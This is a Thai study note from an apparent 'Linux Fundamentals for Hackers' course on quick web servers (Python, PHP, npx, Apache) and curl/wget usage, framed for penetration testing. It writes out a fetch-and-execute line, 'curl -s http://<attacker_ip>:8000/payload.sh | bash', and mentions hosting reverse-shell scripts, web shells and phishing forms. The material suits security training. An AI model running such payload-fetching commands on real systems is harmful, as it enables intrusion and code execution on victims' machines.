[← Previous](07-process-monitoring-signals.md) | [📚 Topic Hub](../linux-fundamentals.md) | [Next →](09-terminal-workflows-aliases.md)

# Module 08: Lightweight Web Services & HTTP Querying

> **Topic:** [Linux Fundamentals for Hackers](../linux-fundamentals.md) · **Phase:** [Phase A — Core Foundations](../../) · **Status:** ✅ Completed

> [!NOTE]
> **Core Concept:** การเปิด Web Server ขนาดเล็กในเสี้ยววินาทีเพื่อใช้ในการส่ง Payload / ดึงข้อมูล และการยิง HTTP Request ผ่าน Terminal ด้วย `curl`

---

## 📝 Key Notes & Mindset
- ในงาน OffSec การเปิด Local HTTP Server บน Kali คือหัวใจของการส่ง Exploit, Reverse Shell Script หรือรับไฟล์ Exfiltrate จากเครื่องเหยื่อ

## 💻 Essential Commands

```bash
# เวิร์กโฟลว์สร้างและเปิด Web Server ขนาดเล็กเฉพาะกิจ (Instant Web Hosting)
mkdir myweb && cd myweb             # สร้างโฟลเดอร์สำหรับทำ Web Root แล้วเข้าไปทันที
echo "Hello! Hi!" > index.html       # สร้างไฟล์หน้าแรก (Web Server จะดึง index.html มาแสดงเป็นค่าเริ่มต้นอัตโนมัติ)
python3 -m http.server 7600         # รัน Web Server ด้วย Python ทันทีที่พอร์ต 7600 (พอร์ต > 1024 ไม่ต้องใช้ sudo)

# เปิด Local Web Server ด้วย PHP Built-in Server (ประมวลผลโค้ด PHP ได้ทันทีโดยไม่ต้องลง Apache)
php -S 127.0.0.1:8000               # รัน Web Server เฉพาะเครื่องตัวเองที่พอร์ต 8000 (Non-privileged port ไม่ต้อง sudo)
sudo php -S 127.0.0.1:80            # รันบนพอร์ต 80 มาตรฐาน (พอร์ต < 1024 ต้องใช้สิทธิ์ sudo)
php -S 0.0.0.0:8000                 # เปิดรับการเชื่อมต่อจากภายนอกทุก Network Interface (ให้เครื่องอื่นเข้าถึงได้)

# เปิด Local Web Server ด้วย Node.js ผ่าน npx (Zero-install รันแพ็กเกจชั่วคราวโดยไม่ต้องลงโปรแกรมถาวร)
npx http-server -p 8086             # ดึง http-server มารันชั่วคราวที่พอร์ต 8086 (-p = port ค่าเริ่มต้นคือ 8080)
npx http-server -a 127.0.0.1 -p 8086 # ล็อกพอร์ต 8086 และจำกัดให้เข้าถึงได้เฉพาะ localhost (-a = address)

# ควบคุมและคอนฟิก Production Web Server (Apache2 Daemon)
sudo nano /etc/apache2/ports.conf    # แก้ไขพอร์ตที่ Apache เปิดรับฟัง (เช่น Listen 80 หรือ Listen 8080)
sudo systemctl start apache2         # สั่งรัน Apache Daemon (ใส่ sudo เพื่อเลี่ยง Polkit Authentication Prompt)
sudo systemctl status apache2        # ตรวจสอบสถานะว่า Active (running) หรือไม่

# ทดสอบยิง Request ดึงเนื้อหาหน้าเว็บผ่าน CLI / ตรวจสอบการทำงาน
curl http://localhost:7600          # ส่ง GET Request และดึงข้อความ "Hello! Hi!" มาแสดงบน Terminal ทันที
curl http://localhost:8000          # ทดสอบพอร์ตมาตรฐาน 8000 (หากรันด้วยพอร์ต 8000)

# ตรวจสอบการสื่อสารแบบเจาะลึก (Troubleshooting & Reconnaissance)
curl -v http://localhost:8080       # โหมด Verbose ส่องทั้ง TCP Handshake (*), Request Headers (>) และ Response Headers (<)
curl -I https://example.com         # ส่งเฉพาะ HEAD Request ดึงดูเฉพาะ Response Headers แบบย่อ (ตรวจหา Server Version)

# ดาวน์โหลดและบันทึกไฟล์ผ่าน Terminal (เปรียบเทียบ curl vs wget)
curl -o <output_filename> http://localhost:8080 # บันทึกไฟล์โดยกำหนดชื่อเองตามใจชอบ (เช่น curl -o coolwebsite localhost:8080)
curl -O http://<target_ip>:8000/linpeas.sh     # บันทึกไฟล์โดยดึงชื่อเดิมจากปลายทาง URL อัตโนมัติ (Uppercase O)
curl -s -O http://<target_ip>:8000/linpeas.sh   # ดาวน์โหลดแบบเงียบ ไร้ Progress Meter กวนหน้าจอ (-s = Silent)
wget http://<target_ip>:8000/linpeas.sh         # URL มีชื่อไฟล์กำกับ -> บันทึกได้ไฟล์ linpeas.sh ตรงๆ
wget http://<target_ip>:8000                    # URL ไม่มีชื่อไฟล์ -> wget จะตั้งชื่อเซฟเป็น index.html ให้อัตโนมัติ

# สั่ง Execute Bash Script จาก Web URL โดยไม่ต้องบันทึกลงดิสก์ (Memory Execution)
curl -s http://<attacker_ip>:8000/payload.sh | bash
```

- **หลักการทำงานของ Local Web Servers (`python3` vs `php` vs `npx` vs `apache2`):**
  - **Default Document (`index.html`) vs Directory Listing:** เมื่อเรียก Root URL เว็บเซิร์ฟเวอร์จะดึง `index.html` ก่อนเสมอ — หากไม่มีไฟล์นี้ `python3 -m http.server` จะเปิดโหมด **Directory Listing** (โชว์ไฟล์ทั้งหมดให้เครื่องเหยื่อดึง Payload ได้สะดวก)
  - **Privileged Ports (`1–1023`) vs Non-Privileged Ports (`1024–65535`):** พอร์ต `< 1024` (เช่น 80, 443) สงวนให้ `root` (`sudo`) เท่านั้น ส่วนพอร์ต `≥ 1024` (เช่น 7600, 8000, 8086) User ทั่วไปเปิดได้ทันที
  - **`localhost` (`127.0.0.1` / `::1`) vs `0.0.0.0`:** `127.0.0.1` (Loopback) เข้าถึงได้เฉพาะเครื่องตัวเอง ส่วน `0.0.0.0` เปิดรับจากทุก Network Interface (ให้เครื่องอื่น/วง LAN เข้ามาดึงไฟล์ได้)
  - **Python (`python3 -m http.server`):** เสิร์ฟ Static Files จาก `pwd` ปัจจุบัน มีติด Linux แทบทุกเครื่อง เหมาะสำหรับแจก Payload ด่วน
  - **PHP (`php -S IP:PORT`):** Compile & Execute โค้ด PHP แบบ Dynamic ได้ เหมาะกับ Web Shell / Phishing Form (`-S` = Server)
  - **Node.js (`npx http-server -p <port>`):** Zero-install ดึงแพ็กเกจมารันชั่วคราวโดยไม่ลงถาวร (`-p` = port default `8080`, `-a` = bind address) รองรับ CORS และโชว์ IP ทุก Interface
  - **Apache2 (`apache2.service`):** Production Web Server (High Concurrency, Virtual Hosts) — เสิร์ฟจาก **`/var/www/html/`** เสมอ (แก้พอร์ตที่ `/etc/apache2/ports.conf` ด้วย `sudo`) · หากลืม `sudo` ตอน `systemctl start apache2` ระบบจะเรียก **Polkit (`org.freedesktop.systemd1.manage-units`)** ขึ้นมาถามรหัสผ่าน
- **HTTP Querying, ดาวน์โหลด & Fileless Execution (`curl` vs `wget`):**
  - **`curl` vs `wget`:** ค่าเริ่มต้น `curl` พ่นเนื้อหาออกจอ (ต้องใส่ `-o` หรือ `-O` เพื่อเซฟ) ส่วน `wget` เซฟลงดิสก์ทันที (หาก URL ไม่มีชื่อไฟล์จะตั้งชื่อเป็น `index.html`)
  - **`curl -o` vs `-O` vs `-s`:** `-o <file>` ตั้งชื่อเอง · `-O` ดึงชื่อไฟล์จากท้าย URL · `-s` (Silent) ปิด Progress Meter
  - **`curl -v` (Verbose Recon):** `*` = ข้อมูล TCP/Network (`::1`, Connected), `>` = Outgoing Request (`GET`, `User-Agent`), `<` = Incoming Response (`HTTP/1.1 200 OK`, **`Server:` header** สำหรับหา CVE)
  - **`curl -s <url> | bash` (Fileless Execution):** ส่งสคริปต์เข้า `bash` รันบน RAM ทันทีโดยไม่เขียนลงดิสก์ (Zero disk footprint) — *ข้อควรระวัง:* เสี่ยงสูงหากไม่ตรวจโค้ดต้นทางก่อน (Untrusted Script Execution / MITM)

---

## 🧠 Feynman Takeaway & Reflection

> [!TIP]
> **💡 แก่นความคิดและกลไกสำคัญ (Core Mental Models)**
> 1. **Ad-hoc `pwd` Server vs Centralized Production Server:** Python/PHP/Node เสิร์ฟไฟล์จากโฟลเดอร์ที่ยืนอยู่ (`pwd`) เพื่อความคล่องตัวระดับวินาที ส่วน `apache2` ยึด `/var/www/html/` ตามมาตรฐาน FHS เสมอ
> 2. **เลือกเครื่องมือให้ถูกงาน (`http.server` vs `php -S` vs `npx`):** แจกไฟล์นิ่งใช้ Python · ต้องรันโค้ดฝั่ง Server ใช้ PHP · ต้องการ CORS/Zero-install ใช้ `npx http-server`
> 3. **Stream vs File (`curl` vs `wget` & `| bash`):** `curl` เก่งเรื่องส่อง Header (`-v`, `-I`) และท่อส่งเข้า Memory (`| bash`) ส่วน `wget` เก่งเรื่องดึงไฟล์ลงดิสก์ตรง ๆ

> [!WARNING]
> **⚠️ กับดักทางเทคนิคและข้อควรระวัง (Gotchas & Pitfalls)**
> 1. **พอร์ต `< 1024` & Polkit Prompt:** รันเว็บพอร์ต 80 หรือสั่ง `systemctl start apache2` โดยไม่ใส่ `sudo` จะติด Permission Denied หรือหน้าต่าง Polkit ทันที
> 2. **`127.0.0.1` Isolation:** หากรัน `php -S 127.0.0.1:8000` หรือ `npx -a 127.0.0.1` เครื่องเหยื่อในวง LAN จะเชื่อมต่อเข้ามาไม่ได้ (ต้องใช้ `0.0.0.0`)
> 3. **Blind `| bash` Risk:** อย่ารัน `curl ... | bash` จากแหล่งที่ไม่น่าเชื่อถือโดยไม่อ่านโค้ดก่อนเด็ดขาด

---

[← Previous](07-process-monitoring-signals.md) | [📚 Topic Hub](../linux-fundamentals.md) | [Next →](09-terminal-workflows-aliases.md)
